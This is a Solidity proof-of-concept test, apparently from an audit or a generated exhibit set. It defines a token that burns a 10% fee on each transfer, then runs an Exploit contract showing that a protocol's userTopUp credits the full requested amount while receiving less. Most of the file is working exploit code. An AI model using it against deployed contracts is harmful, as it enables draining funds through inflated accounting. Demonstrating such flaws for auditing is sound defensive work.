// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L05_r3 {
    string public name = "FeeToken";
    string public symbol = "FEE";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    uint256 public feeBps = 1000; // 10%

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        uint256 fee = (amount * feeBps) / 10000;
        uint256 net = amount - fee;
        balanceOf[to] += net;
        totalSupply -= fee;
        emit Transfer(from, to, net);
        if (fee > 0) emit Transfer(from, address(0), fee);
    }
}

contract Exploit_9020_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        FeeToken_9020_L05_r3 feeToken = new FeeToken_9020_L05_r3();
        address attacker = address(0xB0B);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _attacker(attacker);
        _protocol(address(blueprint));
        _victim(feeWallet);
        _measureToken(address(feeToken));

        // admin enables the fee token as a payment address (normal admin setup)
        blueprint.addPaymentAddress(address(feeToken));

        feeToken.mint(attacker, 1000e18);

        vm.prank(attacker);
        feeToken.approve(address(blueprint), type(uint256).max);

        uint256 amount = 100e18;
        uint256 beforeBal = feeToken.balanceOf(feeWallet);

        vm.prank(attacker);
        blueprint.userTopUp(address(feeToken), amount);

        uint256 received = feeToken.balanceOf(feeWallet) - beforeBal;
        uint256 credited = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 inflation = credited - received;

        _impact("requested_amount", amount);
        _impact("received_amount", received);
        _impact("credited_amount", credited);
        _impact("accounting_inflation", inflation);

        assertEq(credited, amount, "credit not inflated");
        assertLt(received, amount, "payWithERC20 measured receipt");
        assertGt(inflation, 0, "no accounting inflation");
    }
}

